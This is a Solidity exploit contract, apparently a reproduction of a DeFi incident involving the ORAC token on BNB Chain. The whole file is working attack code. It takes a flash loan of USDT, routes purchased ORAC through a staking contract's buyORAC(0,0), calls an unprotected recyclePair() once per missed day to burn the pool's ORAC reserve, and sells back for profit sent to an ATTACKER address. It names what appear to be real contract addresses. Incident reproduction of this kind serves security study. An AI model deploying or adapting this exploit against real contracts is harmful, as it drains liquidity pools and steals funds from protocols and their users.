// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-03 ORAC incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a no-fee Lista Moolah flash
// loan supplies the USDT working capital and the 1e6 dust, so the contract
// starts empty and the USDT left after the loan is pulled back is the profit.
//
// recyclePair() has no access control and advances its lastTime by exactly one
// day per call instead of to the current time. 192 missed days means it can be
// called 192 times in one transaction, burning 1 - 0.9975^192 = 38% of the
// pair's ORAC reserve while leaving the pair's USDT reserve untouched. Buy
// almost all the ORAC first, recycle away the reserve, then sell back into a
// pool that now pays more USDT per ORAC.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IORAC is IERC20 {
    function lastTime() external view returns (uint256);
    function recyclePair() external;
}

interface IStaking {
    function buyORAC(uint256 usdtAmount, uint256 minTokenAmount) external;
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IORAC constant ORAC = IORAC(0xa204f98E95009537Cfa1D70e70c1214d83Ba0ca9);
    address constant PAIR = 0xb9fC1f801d27e6C75930A6246a58A6f643CdD06B; // token0 = USDT, token1 = ORAC
    IStaking constant STAKING = IStaking(0x68E00541aeEC7ee110E15b0cBe2f4fcFA8B720f3);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);

    function run() external payable {
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        ORAC.approve(address(ROUTER), type(uint256).max);
        uint256 flashAmount = USDT.balanceOf(address(MOOLAH)); // all the USDT Moolah holds, no fee
        MOOLAH.flashLoan(address(USDT), flashAmount, "");
        uint256 profit = USDT.balanceOf(address(this));
        USDT.transfer(ATTACKER, profit);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "sender");
        uint256 usdtIn = USDT.balanceOf(address(this)) - 1e6; // keep 1e6 dust for the zero-USDT buyORAC swap

        // 1. Buy ORAC with the Staking contract as receiver (the only receiver ORAC lets the pair send to).
        swap(address(USDT), address(ORAC), usdtIn, address(STAKING));

        // 2. buyORAC(0, 0) swaps nothing and forwards the Staking contract's whole ORAC balance to the caller.
        USDT.transfer(PAIR, 1e6);
        STAKING.buyORAC(0, 0);

        // 3. One recyclePair() per missed day: each burns 0.25% of the pair's ORAC reserve and syncs.
        uint256 calls = (block.timestamp - ORAC.lastTime()) / 86400;
        for (uint256 i = 0; i < calls; i++) {
            ORAC.recyclePair();
        }

        // 4. Sell the ORAC back into the pair whose ORAC reserve was cut while its USDT reserve was not.
        swap(address(ORAC), address(USDT), ORAC.balanceOf(address(this)), address(this));
    }

    function swap(address from, address to, uint256 amount, address receiver) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, receiver, block.timestamp);
    }
}
